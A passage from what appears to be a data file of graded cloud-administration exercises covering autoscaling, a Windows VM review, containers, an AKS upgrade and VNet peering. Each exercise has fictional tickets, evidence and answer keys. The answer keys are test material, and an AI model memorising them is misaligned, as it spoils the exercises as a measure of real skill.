        prompt: "Which of these would cause trouble in an autoscale setting? Choose all that apply.",
        options: [
          { id: "noin", label: "A scale-out rule with no matching scale-in rule" },
          { id: "close", label: "Scale out above 70% and scale in below 65%" },
          { id: "min1", label: "A minimum of one instance for a shop that must stay up" },
          { id: "pair", label: "A scale-out rule and a scale-in rule with a wide gap between them" },
          { id: "avg", label: "Averaging CPU over 10 minutes so a 30-second burst is ignored" },
        ],
        answer: ["noin", "close", "min1"],
        explanation:
          "Lesson 2: without a scale-in rule the group grows and never shrinks. Thresholds that are too close cause flapping, and a minimum of one removes redundancy. A rule pair with a wide gap and an averaging window are exactly how the lesson says to do it.",
      },
      {
        id: "cooldown",
        kind: "single",
        lesson: 3,
        prompt: "New instances pass the health probe about 4 minutes after they are created. What cool-down should the rules use?",
        options: [
          { id: "a", label: "Longer than the 4 minute boot time, and longer on scale in than on scale out, for example 10 minutes out and 15 minutes in" },
          { id: "b", label: "No cool-down, so the group reacts as fast as possible" },
          { id: "c", label: "1 minute on both rules, so it reacts quickly" },
          { id: "d", label: "The same 1 minute on scale in, so the bill drops quickly after the sale" },
        ],
        answer: "a",
        explanation:
          "Lesson 3: a cool-down shorter than the boot time lets a second and third scale-out fire before the first instances are ready, so you overshoot. Scaling in more slowly keeps capacity through a short dip, so a longer scale-in cool-down is the safe choice.",
      },
      {
        id: "schedule",
        kind: "single",
        lesson: 3,
        prompt: "The sale starts at 9am and instances take 4 minutes to be ready. What else should you add, and why?",
        options: [
          { id: "a", label: "A scheduled profile that raises the minimum shortly before 9am and lowers it in the evening, with the metric rules kept as the safety net" },
          { id: "b", label: "A schedule only, and delete the metric rules" },
          { id: "c", label: "Raise the minimum to 10 for the whole year" },
          { id: "d", label: "Nothing: metric rules react before load arrives" },
        ],
        answer: "a",
        explanation:
          "Lesson 3: metrics react after load arrives and new instances need minutes to boot, so for a spike you can predict, a schedule prepares capacity first. Keep the metric rules for traffic that differs from the forecast. A year-round minimum of 10 is the cost Olivia wants to avoid. Check the time zone of the schedule so it does not start late.",
      },
      {
        id: "test",
        kind: "order",
        lesson: 5,
        prompt: "Put the test in a sensible order.",
        items: [
          { id: "load", label: "Generate CPU load on the instances and watch the metric, the count and the scale activity log" },
          { id: "plan", label: "Write down the expected result: when it should scale out, how many instances, how fast" },
          { id: "report", label: "Report the numbers: time to first scale-out, peak count, time back to the minimum, and test cost" },
          { id: "base", label: "Record the starting state in a non-production copy: instance count and CPU" },
          { id: "stop", label: "Stop the load and check the instances scale back in to the minimum at the intended speed" },
        ],
        answer: ["plan", "base", "load", "stop", "report"],
        explanation:
          "Lesson 5: know the expected result first, record a baseline so results can be compared, generate load that touches the rule's metric, then test scale in as well as scale out. Finish with numbers, not 'it works', and remove the test environment so it does not stay at maximum size and cost money.",
      },
    ],
  },
  {
    path: "cloud-administration",
    module: "deploying-windows-virtual-machines",
    slug: "deploy-a-windows-file-server-vm",
    ticket: {
      id: "REQ-3019",
      title: "Deploy a Windows Server VM",
      priority: "Normal",
      from: "Sofia Patel, Cloud Finance Lead",
      request:
        "We need a Windows server in the cloud for the finance application, reachable only by the finance team. The first draft of the deployment is below. Please review it and tell me what to change before anyone builds it.",
      requirements: [
        "Use the evidence on this page: Sofia's note, the draft deployment settings and the current network rules.",
        "Complete all seven parts. A part counts only when your answer is correct; you can try again as often as you like.",
        "The company is fictional and every address is a private or documentation address.",
      ],
    },
    evidence: [
      {
        id: "note",
        title: "Sofia's note",
        kind: "email",
        body:
          "Subject: Finance server\n\nHi,\nThe finance team works from the office and from home. They must be able to open the server with Remote Desktop, but I do not want it on the internet. Please tag it so my cost centre is charged, and make sure we are not paying for a Windows licence we already own. The office has Windows Server licences with Software Assurance.\nThanks, Sofia",
      },
      {
        id: "draft",
        title: "Draft deployment settings (portal defaults)",
        kind: "table",
        body:
          "Setting | Draft value\nName | vm-fin-prod-weu-001\nImage | Windows Server 2012 R2 Datacenter\nAdmin username | administrator\nPublic IP address | Yes (created by default)\nInbound rule | RDP 3389 from Any\nData | Stored on the D: temporary drive\nTags | None\nDNS servers | Azure default\nLicence | Pay-as-you-go",
      },
      {
        id: "nsg",
        title: "Inbound rules on the draft's network security group",
        kind: "log",
        body:
          "PRIORITY  NAME             PORT  SOURCE          ACTION\n1000      allow-rdp        3389  Any             Allow\n65000     AllowVnetInBound Any   VirtualNetwork  Allow\n65500     DenyAllInBound   Any   Any             Deny",
      },
      {
        id: "network",
        title: "Network facts",
        kind: "note",
        body:
          "The finance VM will sit in the virtual network vnet-fin-prod-weu (10.20.0.0/16). The office reaches that network over a site-to-site VPN. The domain controller dc01 is at 10.20.0.4 and the domain is corp.contoso.com. Remote workers connect to the office VPN first.",
      },
    ],
    parts: [
      {
        id: "fixes",
        kind: "multi",
        lesson: 1,
        prompt: "Which settings in the draft must be changed before the server is built?",
        options: [
          { id: "image", label: "The image: Windows Server 2012 R2 is no longer supported" },
          { id: "user", label: "The admin username: administrator is not allowed and is an obvious choice" },
          { id: "tags", label: "The tags: there are none, so the cost cannot be traced" },
          { id: "region", label: "The region name, because it contains weu" },
          { id: "rdp", label: "The public IP and the open RDP rule" },
        ],
        answer: ["image", "user", "tags", "rdp"],
        explanation:
          "Lesson 1: use a current supported Windows Server image, avoid an obvious or disallowed administrator name, add tags at creation, and avoid the default public IP and open RDP port. The name follows the naming convention, so it is fine.",
      },
      {
        id: "image",
        kind: "single",
        lesson: 1,
        prompt: "Which image should replace the old one?",
        options: [
          { id: "a", label: "MicrosoftWindowsServer WindowsServer 2022-datacenter-azure-edition" },
          { id: "b", label: "Windows Server 2008 R2, because the finance app is old" },
          { id: "c", label: "An unnamed image from an unknown marketplace publisher" },
          { id: "d", label: "Ubuntu Server, because it costs less" },
        ],
        answer: "a",
        explanation:
          "Lesson 1: the requirement is a current Windows Server from the MicrosoftWindowsServer publisher, such as 2022 or 2025 Azure Edition. An unsupported version or an image from an unknown publisher adds risk.",
      },
      {
        id: "rdp-risk",
        kind: "single",
        lesson: 2,
        prompt: "What is wrong with the rule allow-rdp: 3389 from Any?",
        options: [
          { id: "a", label: "It exposes RDP to the whole internet, where password guessing starts within hours" },
          { id: "b", label: "Nothing, because the Windows password protects the server" },
          { id: "c", label: "It blocks the finance team from connecting" },
          { id: "d", label: "It stops Azure from patching the server" },
        ],
        answer: "a",
        explanation:
          "Lesson 2: an RDP port open to Any is one of the most attacked things on the internet. The password is the only barrier, and it will be guessed at constantly.",
      },
      {
        id: "access",
        kind: "single",
        lesson: 2,
        prompt: "Staff reach the office VPN, which reaches the virtual network. What is the best access design for the finance team?",
        options: [
          { id: "a", label: "No public IP; remove the open rule and have staff connect to the private IP over the VPN, or use Bastion" },
          { id: "b", label: "Keep the public IP but change RDP to port 3390" },
          { id: "c", label: "Keep RDP open to Any but add a long local administrator password" },
          { id: "d", label: "Give every finance user the shared local administrator password" },
        ],
        answer: "a",
        explanation:
          "Lesson 2: a private IP reached over a VPN gives office-style access with no inbound port from the internet, and Bastion is the managed alternative on port 443. Changing the port hides nothing, and a shared password means nobody is accountable.",
      },
      {
        id: "storage",
        kind: "single",
        lesson: 3,
        prompt: "The draft puts the finance data on the D: temporary drive. What should happen instead?",
        options: [
          { id: "a", label: "Attach a managed data disk, initialise and format it, and store the data there" },
          { id: "b", label: "Keep it on D:, because it is the fastest drive" },
          { id: "c", label: "Keep it on the C: OS disk, next to Windows" },
          { id: "d", label: "Store it on a public IP address" },
        ],
        answer: "a",
        explanation:
          "Lesson 3: the temporary disk is lost when the VM is moved or deallocated, and application data should not share the OS disk. A new data disk arrives raw, so it must be initialised, partitioned and formatted inside Windows.",
      },
      {
        id: "domain-order",
        kind: "order",
        lesson: 4,
        prompt: "Put the steps of joining the server to the corp.contoso.com domain in a sensible order.",
        items: [
          { id: "gpo", label: "Check the computer account is in the right OU and Group Policy applied" },
          { id: "test", label: "Test that the VM can resolve the domain and reach the domain controller" },
          { id: "join", label: "Join the domain with a delegated account and restart" },
          { id: "restart", label: "Restart the VM so it picks up the new DNS settings" },
          { id: "dns", label: "Point the virtual network's DNS servers at the domain controller, 10.20.0.4" },
        ],
        answer: ["dns", "restart", "test", "join", "gpo"],
        explanation:
          "Lesson 4: DNS is the usual cause of failure, so point the network at the domain controller and restart the VM first, test name resolution, then join with a delegated account into the right OU, and finally confirm the computer account and Group Policy.",
      },
      {
        id: "licence",
        kind: "table",
        lesson: 5,
        prompt: "Sofia asked not to pay twice for Windows. For each statement about licensing, say whether it is true.",
        columns: ["True or false"],
        rows: [
          { id: "ahb", label: "The Azure Hybrid Benefit can use eligible licences with Software Assurance, once the licence type is set on the VM", cells: [{ id: "ahb-tf", column: "True or false" }] },
          { id: "auto", label: "The benefit applies by itself to any on-premises licence, with no setting needed", cells: [{ id: "auto-tf", column: "True or false" }] },
          { id: "cal", label: "Client access licences for the users may still be needed, because the VM price does not include them", cells: [{ id: "cal-tf", column: "True or false" }] },
        ],
        options: [
          { id: "true", label: "True" },
          { id: "false", label: "False" },
          { id: "aws", label: "True only on AWS" },
        ],
        answer: { "ahb-tf": "true", "auto-tf": "false", "cal-tf": "true" },
        explanation:
          "Lesson 5: Hybrid Benefit is a licensing right you must own and then set as the VM's licence type; it does not apply by itself. CALs and RDS CALs are not included in the Azure price. Keep a record of who confirmed the licences.",
      },
    ],
  },
  {
    path: "cloud-administration",
    module: "containers-fundamentals",
    slug: "run-a-container-instead-of-a-vm",
    ticket: {
      id: "REQ-3024",
      title: "Run a Container Instead of a VM",
      priority: "Normal",
      from: "Jamal Okafor, Developer",
      request:
        "Our little API sits on a VM we barely use. Could it be a container instead? It needs to answer on HTTPS, and I would like to know what we give up and roughly what it saves.",
      requirements: [
        "Use the evidence on this page: Jamal's note, the API's details and the price sheet.",
        "Complete all six parts. A part counts only when your answer is correct; you can try again as often as you like.",
        "The company is fictional. The prices are illustrative figures for this exercise, not real Azure prices.",
      ],
    },
    evidence: [
      {
        id: "note",
        title: "Jamal's note",
        kind: "email",
        body:
          "Subject: shop-api on a container?\n\nHi,\nshop-api runs on one VM that is on 24 hours a day, but real traffic is about 4 hours a day. It is a Linux app that keeps nothing on its own disk: orders go to the database. It must be reachable over HTTPS, and traffic can grow on busy days. We do not run Kubernetes and have nobody to look after a cluster. Thanks, Jamal",
      },
      {
        id: "api",
        title: "shop-api details",
        kind: "table",
        body:
          "Item | Value\nCurrent host | vm-shop-api (Standard_B2s, Linux), patched by us\nSize needed | 0.5 vCPU and 1 GB\nImage | shop-api:1.4.2 built, not yet in a registry\nRegistry | none yet\nStartup after idle | A slow first answer is acceptable\nSecrets | Database password held today in a script",
      },
      {
        id: "prices",
        title: "Illustrative monthly price sheet",
        kind: "table",
        body:
          "Item | Cost per month\nVM running 24 hours a day | 35\nContainer Apps, scale to zero, about 4 busy hours a day | 8\nContainer Instances, one container, always on | 30\nAKS, two nodes | 140\nAzure Container Registry, Basic | 5",
      },
    ],
    parts: [
      {
        id: "service",
        kind: "single",
        lesson: 5,
        prompt: "Which service is the simplest one that meets Jamal's needs?",
        options: [
          { id: "a", label: "Azure Container Apps: HTTPS ingress and autoscale with no cluster to run" },
          { id: "b", label: "Azure Kubernetes Service, because it is the most popular" },
          { id: "c", label: "Azure Container Instances, because it has built-in HTTPS and autoscale" },
          { id: "d", label: "Keep the VM and install Docker on it" },
        ],
        answer: "a",
        explanation:
          "Lesson 5: choose the simplest service that meets the requirements. Container Apps gives HTTPS ingress and scaling without a cluster, and nobody here can look after one. Container Instances has no built-in HTTPS or autoscale (Lesson 3), and AKS is more work than one small app needs.",
      },
      {
        id: "fit",
        kind: "multi",
        lesson: 1,
        prompt: "Which facts make shop-api a good fit for a container? Choose all that apply.",
        options: [
          { id: "stateless", label: "It keeps nothing on its own disk, because orders go to the database" },
          { id: "linux", label: "It is a Linux app, so a Linux container runs it" },
          { id: "idle", label: "It is mostly idle, so it can scale down" },
          { id: "kernel", label: "It needs a custom kernel module on the host" },
          { id: "desktop", label: "It needs a full desktop to configure" },
        ],
        answer: ["stateless", "linux", "idle"],
        explanation:
          "Lesson 1: containers are ephemeral, so data belongs elsewhere, and a Linux container needs a Linux kernel. Needing a kernel feature or a full desktop is a reason to keep a VM.",
      },
      {
        id: "registry",
        kind: "table",
        lesson: 2,
        prompt: "Choose the right choice for getting the image to the service.",
        columns: ["Choice"],
        rows: [
          { id: "name", label: "Registry name", cells: [{ id: "name-v", column: "Choice" }] },
          { id: "tag", label: "Image tag", cells: [{ id: "tag-v", column: "Choice" }] },
          { id: "auth", label: "How the app pulls the image", cells: [{ id: "auth-v", column: "Choice" }] },
        ],
        options: [
          { id: "n1", label: "acrshopdemo01 (unique, letters and numbers only)" },
          { id: "n2", label: "acr-shop-demo (contains hyphens)" },
          { id: "t1", label: "shop-api:1.4.2" },
          { id: "t2", label: "shop-api:latest" },
          { id: "a1", label: "A managed identity with the AcrPull role" },
          { id: "a2", label: "The registry admin account password in the app settings" },
        ],
        answer: { "name-v": "n1", "tag-v": "t1", "auth-v": "a1" },
        explanation:
          "Lesson 2: a registry name is globally unique and letters and numbers only. Version tags allow a rollback where latest hides what runs. A managed identity with AcrPull avoids shared passwords.",
      },
      {
        id: "secret",
        kind: "single",
        lesson: 3,
        prompt: "Where should the database password go?",
        options: [
          { id: "a", label: "In Key Vault or the platform's secret store, passed to the app at run time" },
          { id: "b", label: "Baked into the image so it always travels with the app" },
          { id: "c", label: "In a plain environment variable in a deployment script kept in the repository" },
          { id: "d", label: "Inside the container's own disk" },
        ],
        answer: "a",
        explanation:
          "Lesson 3: keep secrets in Key Vault or the platform's secret store, never in the image or in plain scripts. Anyone who can pull an image can read what is inside it, and the container's own disk is lost on restart.",
      },
      {
        id: "gives-up",
        kind: "multi",
        lesson: 5,
        prompt: "What does Jamal give up by leaving the VM? Choose all that apply.",
        options: [
          { id: "signin", label: "Signing in to the host and choosing its operating system" },
          { id: "disk", label: "A persistent local disk" },
          { id: "cold", label: "An instant first answer after the app has been idle" },
          { id: "https", label: "HTTPS on the app" },
          { id: "patch", label: "Host patching, which the provider does instead" },
        ],
        answer: ["signin", "disk", "cold"],
        explanation:
          "Lesson 5: a container service gives less control in return for less administration, so count sign-in, a persistent disk and the cold start after idle. HTTPS comes with ingress, and host patching becomes the provider's job.",
      },
      {
        id: "order",
        kind: "order",
        lesson: 2,
        prompt: "Put the steps in order to get the container live.",
        items: [
          { id: "test", label: "Check the app answers over HTTPS before switching traffic" },
          { id: "registry", label: "Create the registry" },
          { id: "env", label: "Create the Container Apps environment" },
          { id: "build", label: "Build and push the image with a version tag" },
          { id: "app", label: "Create the container app with external ingress and scale 0 to 3" },
          { id: "vm", label: "Only then retire the old VM" },
        ],
        answer: ["registry", "build", "env", "app", "test", "vm"],
        explanation:
          "Lessons 2, 3 and 5: the image needs a registry first, the environment holds the app, and traffic only moves after an HTTPS check. Deleting the old VM before testing leaves no way back.",
      },
    ],
  },
  {
    path: "cloud-administration",
    module: "kubernetes-workloads-scaling-and-gitops",
    slug: "upgrade-the-cluster-without-downtime",
    ticket: {
      id: "CHG-3025",
      title: "Upgrade the Cluster Without Downtime",
      priority: "High",
      from: "Priya Nair, Platform Lead",
      request:
        "The AKS version is going out of support and the cluster has to be upgraded during business hours without dropping customer traffic. Before we start, check that the shop workloads will survive node drains, and tell me which settings must be fixed first. Everything is deployed from Git, so changes go in as pull requests.",
      requirements: [
        "Use the evidence on this page: Priya's note, the Deployment summary, the pod listing and the repository layout.",
        "Complete all eight parts. A part counts only when your answer is correct; you can try again as often as you like.",
      ],
    },
    evidence: [
      {
        id: "note",
        title: "Priya's note",
        kind: "email",
        body:
          "Subject: AKS upgrade on Thursday at 11:00\n\nHi,\nThe node pool upgrade drains nodes one at a time, which evicts the pods on each node. Last time we upgraded, the checkout service went offline for about two minutes. The shop namespace is deployed by Flux from the shop-config repository. Please tell me what is wrong with how the workloads are set up and what order to do things in.\nThanks, Priya",
      },
      {
        id: "deploy",
        title: "Deployment summary (namespace shop)",
        kind: "table",
        body:
          "Deployment | Replicas | Image | Readiness probe | Requests | PodDisruptionBudget\nweb | 3 | shop/web:1.4.2 | /healthz | cpu 250m, memory 256Mi | none\ncheckout | 1 | shop/checkout:latest | none | none | none\nreports | 2 | shop/reports:2.0.1 | /ready | cpu 500m, memory 1Gi | minAvailable 1",
      },
      {
        id: "pods",
        title: "Pod listing during last month's drain",
        kind: "log",
        body:
          "$ kubectl get pods --namespace shop\n\nNAME                        READY   STATUS    RESTARTS   AGE\nweb-6d9f7c5b8-4kx2p         1/1     Running   0          6d\nweb-6d9f7c5b8-9tqmv         1/1     Running   0          6d\nweb-6d9f7c5b8-zw7sd         1/1     Running   0          6d\ncheckout-7c4b6d9f5-p8n2x    0/1     Running   0          9s\nreports-5b8f6c7d4-2jhq9     1/1     Running   0          6d\nreports-5b8f6c7d4-m6vcb     1/1     Running   0          6d\n\nThe checkout pod shows Running but not Ready; the service sent it traffic anyway.",
      },
      {
        id: "repo",
        title: "shop-config repository",
        kind: "note",
        body:
          "apps/web/        Deployment, Service\napps/checkout/   Deployment, Service\napps/reports/    Deployment, Service, PodDisruptionBudget\nclusters/prod/   Flux Kustomization (prune enabled, path ./apps)\n\nChanges go in through pull requests to main. Flux reconciles the cluster from main.",
      },
    ],
    parts: [
      {
        id: "replicas",
        kind: "single",
        lesson: 1,
        prompt: "Why did checkout go offline during the last drain?",
        options: [
          { id: "a", label: "It has one replica, so when its node was drained the only pod was evicted and nothing was left to take traffic until the new pod started." },
          { id: "b", label: "Deployments cannot be moved between nodes." },
          { id: "c", label: "The Service type must be NodePort for drains to work." },
          { id: "d", label: "The ConfigMap was missing." },
        ],
        answer: "a",
        explanation:
          "Lesson 1: a Deployment keeps the replica count right by starting a new pod elsewhere, but with one replica there is a gap while it starts. Several replicas, spread across nodes, let a drain take one pod at a time.",
      },
      {
        id: "readiness",
        kind: "single",
        lesson: 1,
        prompt: "The pod listing shows checkout Running but 0/1 Ready, and the Service still sent it traffic. Which fix belongs in the pull request?",
        options: [
          { id: "a", label: "Add a readiness probe to checkout so the Service sends traffic only when the pod can answer." },
          { id: "b", label: "Change the Service to type LoadBalancer." },
          { id: "c", label: "Remove the label selector from the Service." },
          { id: "d", label: "Restart the pod by hand with kubectl and leave the Deployment alone." },
        ],
        answer: "a",
        explanation:
          "Lesson 1: a readiness probe tells Kubernetes when a new pod can receive traffic, so a rollout or a replacement pod does not send users to a pod that is still starting. Note that checkout has no probe in the Deployment summary.",
      },
      {
        id: "tag",
        kind: "single",
        lesson: 1,
        prompt: "checkout uses the image shop/checkout:latest. What should change?",
        options: [
          { id: "a", label: "Pin the image to a version tag or digest so every pod, including the replacement pods, runs the same code and a rollout can be repeated or undone." },
          { id: "b", label: "Nothing: latest is always the safest tag." },
          { id: "c", label: "Use a different tag on every node." },
          { id: "d", label: "Put the image tag in a Secret so it is hidden." },
        ],
        answer: "a",
        explanation:
          "Lesson 1: the latest tag means two pods can run different code, which makes rollouts unpredictable. A pinned version also makes kubectl rollout undo and a Git revert meaningful.",
      },
      {
        id: "pdb",
        kind: "table",
        lesson: 2,
        prompt: "Decide what each workload needs in the pull request so a drain never takes all of its pods at once.",
        columns: ["Deployment", "Change needed"],
        rows: [
          { id: "web", label: "web (3 replicas, no PodDisruptionBudget)", cells: [{ id: "web", column: "Change needed" }] },
          { id: "checkout", label: "checkout (1 replica, no PodDisruptionBudget)", cells: [{ id: "checkout", column: "Change needed" }] },
          { id: "reports", label: "reports (2 replicas, minAvailable 1)", cells: [{ id: "reports", column: "Change needed" }] },
        ],
        options: [
          { id: "pdb", label: "Add a PodDisruptionBudget (for example minAvailable 2)" },
          { id: "scale", label: "Raise replicas to at least 2, then add a PodDisruptionBudget" },
          { id: "none", label: "Nothing: it is already protected" },
        ],
        answer: { web: "pdb", checkout: "scale", reports: "none" },
        explanation:
          "Lesson 2: a PodDisruptionBudget limits how many pods may be down during a node drain or upgrade. A single replica with a budget of one available would block the drain, so checkout needs more replicas first. reports already has two replicas and minAvailable 1.",
      },
      {
        id: "requests",
        kind: "single",
        lesson: 2,
        prompt: "checkout has no requests or limits, and Priya wants an autoscaler for the day of the upgrade. What must be set first?",
        options: [
          { id: "a", label: "CPU and memory requests: the scheduler places pods by them, and the HPA's CPU percentage is a percentage of the request." },
          { id: "b", label: "Only a memory limit; the HPA needs nothing else." },
          { id: "c", label: "A Helm chart; autoscalers work only on Helm releases." },
          { id: "d", label: "Nothing: with no settings the pod is Guaranteed and always scheduled." },
        ],
        answer: "a",
        explanation:
          "Lesson 2: a pod with no requests is BestEffort, so it is first to be evicted when a node runs short of memory, and the HPA cannot calculate a percentage without a CPU request.",
      },
      {
        id: "capacity",
        kind: "single",
        lesson: 2,
        prompt: "During an upgrade the pool temporarily has less room, and pods may be Pending. Which setting helps the replacement pods find room?",
        options: [
          { id: "a", label: "The cluster autoscaler on the node pool, with a maximum high enough for the HPA's maximum replicas." },
          { id: "b", label: "Lowering the memory limit to 1Mi." },
          { id: "c", label: "Deleting the readiness probes." },
          { id: "d", label: "Setting the HPA maximum much higher than the cluster autoscaler maximum." },
        ],
        answer: "a",
        explanation:
          "Lesson 2: the HPA adds pods and the cluster autoscaler adds the room for them. An HPA maximum higher than the node pool maximum leaves new pods Pending.",
      },
      {
        id: "gitops",
        kind: "single",
        lesson: 4,
        prompt: "Priya's colleague wants to fix checkout quickly with kubectl scale during the change window. What will happen with Flux and how should the fix be made?",
        options: [
          { id: "a", label: "Flux will put the old replica count back at the next reconciliation, so make the change in a pull request to the shop-config repository." },
          { id: "b", label: "The manual change is kept forever because Flux only watches for new files." },
          { id: "c", label: "Flux deletes the whole namespace." },
          { id: "d", label: "Delete the Flux Kustomization first, then edit in the cluster." },
        ],
        answer: "a",
        explanation:
          "Lesson 4: GitOps makes Git the single place for desired state. A manual change that drifts from Git is detected and can be reverted by self-heal, so manual fixes made during an incident must be written back to Git.",
      },
      {
        id: "order",
        kind: "order",
        lesson: 4,
        prompt: "Put the work in order for Thursday.",
        items: [
          { id: "upgrade", label: "Upgrade the node pool during the agreed window and watch the pods stay Ready" },
          { id: "pr", label: "Open a pull request with the pinned image, readiness probe, replicas and PodDisruptionBudget" },
          { id: "test", label: "Check in a test namespace that a drain keeps the app available" },
          { id: "merge", label: "Have the pull request reviewed and merged so Flux applies it" },
          { id: "verify", label: "Confirm kubectl get pods shows every shop pod Ready before starting" },
        ],
        answer: ["pr", "merge", "verify", "test", "upgrade"],
        explanation:
          "Lessons 1, 2 and 4: fix the workloads through Git first, let Flux apply it, confirm the pods are healthy, test the drain behaviour safely, and only then change the nodes. Upgrading before the fixes land would repeat last month's outage.",
      },
    ],
  },
  {
    path: "cloud-administration",
    module: "routing-peering-and-vnet-connectivity",
    slug: "connect-two-virtual-networks",
    ticket: {
      id: "CHG-3029",
      title: "Connect Two Virtual Networks",
      priority: "Normal",
      from: "Marcus Webb, IT Manager",
      request:
        "Finance and Sales both need the shared services network (DNS and management tools), but Sales must not be able to reach Finance. Design the peering, prove the rule with tests, and record the results.",
      requirements: [
        "Hub-and-spoke",
        "No spoke-to-spoke traffic",
        "Non-overlapping ranges",
        "Document the routes",
      ],
    },
    evidence: [
      {
        id: "note",
        title: "Marcus's note",
        kind: "email",
        body:
          "Subject: Shared services\n\nHi,\nThe three networks already exist in West Europe and nothing is connected yet. Finance needs the shared tools. Sales needs them too, but the auditors will ask me to show that Sales cannot reach Finance, so I want it provable. HR will also want a network of its own next month.\nThanks, Marcus",
      },
      {
        id: "vnets",
        title: "Existing virtual networks",
        kind: "log",
        body:
          "$ az network vnet list --query \"[].{name:name, space:addressSpace.addressPrefixes[0]}\" --output table\n\nName          Space\n------------  -------------\nvnet-shared   10.10.0.0/16\nvnet-fin      10.20.0.0/16\nvnet-sales    10.30.0.0/16",
      },
      {
        id: "peerings",
        title: "Peerings after Friday's first attempt",
        kind: "log",
        body:
          "$ az network vnet peering list --resource-group rg-fin --vnet-name vnet-fin --query \"[].{name:name, state:peeringState}\" --output table\n\nName           State\n-------------  ---------\nfin-to-shared  Initiated\n\n$ az network vnet peering list --resource-group rg-shared --vnet-name vnet-shared --query \"[].{name:name, state:peeringState}\" --output table\n\n(no results)",
      },
      {
        id: "audit",
        title: "A change from last quarter (different company network)",
        kind: "note",
        body:
          "A hub firewall (10.0.1.4) was added. Spoke A had a user-defined route sending 10.30.0.0/16 to the firewall, but Spoke B had none. Users reported that connections from A to B hang after the first packet. The firewall log shows SYN packets and no SYN-ACK.",
      },
    ],
    parts: [
      {
        id: "routes",
        kind: "table",
        lesson: 1,
        prompt:
          "Once vnet-fin is peered with vnet-shared only, what is the next hop type for traffic from a Finance VM to each destination? Pick one for each address.",
        columns: ["Destination", "Next hop type"],
        rows: [
          { id: "own", label: "10.20.1.4 (another Finance VM)", cells: [{ id: "own", column: "Next hop type" }] },
          { id: "shared", label: "10.10.1.4 (shared services)", cells: [{ id: "shared", column: "Next hop type" }] },
          { id: "sales", label: "10.30.1.4 (a Sales VM)", cells: [{ id: "sales", column: "Next hop type" }] },
          { id: "web", label: "198.51.100.25 (a public website)", cells: [{ id: "web", column: "Next hop type" }] },
        ],
        options: [
          { id: "vnet", label: "Virtual network" },
          { id: "peer", label: "Peered virtual network (VNetPeering)" },
          { id: "none", label: "None (the packet is dropped)" },
          { id: "internet", label: "Internet" },
          { id: "appliance", label: "Virtual appliance" },
        ],
        answer: { own: "vnet", shared: "peer", sales: "none", web: "internet" },
        explanation:
          "Lesson 1: the system routes send the network's own range to the virtual network, a peering adds a route to the peered range, public addresses go to the internet, and private ranges that no network or peering covers go to None. Longest prefix match picks the most specific route, so 10.10.0.0/16 beats the broad private-range route.",
      },
      {
        id: "state",
        kind: "single",
        lesson: 3,
        prompt: "Friday's peering from Finance to shared services still shows Initiated and nothing connects. What is wrong?",
        options: [
          { id: "a", label: "Only one side was created. A peering needs a link in each direction, so create shared-to-fin on vnet-shared and both sides become Connected." },
          { id: "b", label: "Peerings take an hour to become Connected, so wait and test again." },
          { id: "c", label: "The ranges overlap, so the peering must be deleted and rebuilt with a VPN gateway." },
          { id: "d", label: "Peering only works inside one region, so the networks must be moved." },
        ],
        answer: "a",
        explanation:
          "Lesson 3: each side has its own peering object and traffic flows only when both are Connected. The portal creates both, but the CLI needs one command per side. Here the ranges (10.10, 10.20, 10.30) do not overlap and global peering is supported anyway.",
      },
      {
        id: "design",
        kind: "multi",
        lesson: 4,
        prompt: "Which parts belong in the design that meets Marcus's rules? Choose all that apply.",
        options: [
          { id: "hub", label: "Make vnet-shared the hub, peered with vnet-fin and with vnet-sales" },
          { id: "nodirect", label: "Create no peering between vnet-fin and vnet-sales" },
          { id: "ranges", label: "Keep the three address ranges distinct, with room for more spokes" },
          { id: "mesh", label: "Peer all three networks to each other, to be safe" },
          { id: "transit", label: "Rely on the hub to pass Sales traffic through to Finance" },
          { id: "same", label: "Move Sales into 10.20.0.0/16 so the two spokes share one range" },
        ],
        answer: ["hub", "nodirect", "ranges"],
        explanation:
          "Lesson 4: a hub-and-spoke design uses non-transitive peering, so two spokes cannot reach each other unless you peer them or route through a firewall. A full mesh is the mistake the lesson warns about, and overlapping ranges cannot be peered at all.",
      },
      {
        id: "reach",
        kind: "table",
        lesson: 3,
        prompt: "With the design in place and both sides of each peering Connected, can each source reach each destination? Pick one for each.",
        columns: ["From and to", "Result"],
        rows: [
          { id: "fin_shared", label: "Finance to shared services", cells: [{ id: "fin_shared", column: "Result" }] },
          { id: "sales_fin", label: "Sales to Finance", cells: [{ id: "sales_fin", column: "Result" }] },
          { id: "sales_shared", label: "Sales to shared services", cells: [{ id: "sales_shared", column: "Result" }] },
          { id: "shared_fin", label: "Shared services to Finance", cells: [{ id: "shared_fin", column: "Result" }] },
        ],
        options: [
          { id: "yes", label: "Reachable, if the security rules allow it" },
          { id: "no", label: "Not reachable: no peering and no route" },
          { id: "firewall", label: "Reachable only through a firewall that must be added" },
          { id: "gateway", label: "Reachable only after a VPN gateway is added" },
        ],
        answer: { fin_shared: "yes", sales_fin: "no", sales_shared: "yes", shared_fin: "yes" },
        explanation:
          "Lessons 3 and 4: a connected peering works in both directions, and it is not transitive, so Sales cannot use the hub to reach Finance. Peering also does not remove security rules: the NSGs on each side still decide what is allowed.",
      },
      {
        id: "hr",
        kind: "single",
        lesson: 4,
        prompt: "HR will get its own spoke next month and must be peered to the hub. Which range should vnet-hr use?",
        options: [
          { id: "a", label: "10.40.0.0/16" },
          { id: "b", label: "10.20.0.0/16, the same as Finance, to keep things simple" },
          { id: "c", label: "10.10.5.0/24, inside the hub's range" },
          { id: "d", label: "10.0.0.0/8" },
        ],
        answer: "a",
        explanation:
          "Lessons 3 and 4: the two sides of a peering must not overlap, so each spoke needs its own free block. 10.20.0.0/16 is Finance, 10.10.5.0/24 sits inside the hub, and 10.0.0.0/8 contains every other network.",
      },
      {
        id: "firewall",
        kind: "single",
        lesson: 4,
        prompt:
          "Next quarter Marcus asks for Sales to reach one Finance reporting server, and only that. What is the controlled way to allow it?",
        options: [
          { id: "a", label: "Put a firewall in the hub, add a user-defined route on each spoke to send the other spoke's range to it, and turn on allow forwarded traffic on the peerings." },
          { id: "b", label: "Add a direct peering between Sales and Finance and rely on NSGs alone." },
          { id: "c", label: "Enable gateway transit on both peerings." },
          { id: "d", label: "Give the reporting server a public IP address so Sales can reach it." },
        ],
        answer: "a",
        explanation:
          "Lesson 4: to allow spoke-to-spoke traffic in a controlled way you put a firewall in the hub, route the spokes through it and allow forwarded traffic, so the firewall decides what is permitted. Gateway transit is for sharing a VPN gateway.",
      },
      {
        id: "asymmetric",
        kind: "single",
        lesson: 6,
        prompt: "Read the change from last quarter. Why do connections from Spoke A to Spoke B hang after the first packet?",
        options: [
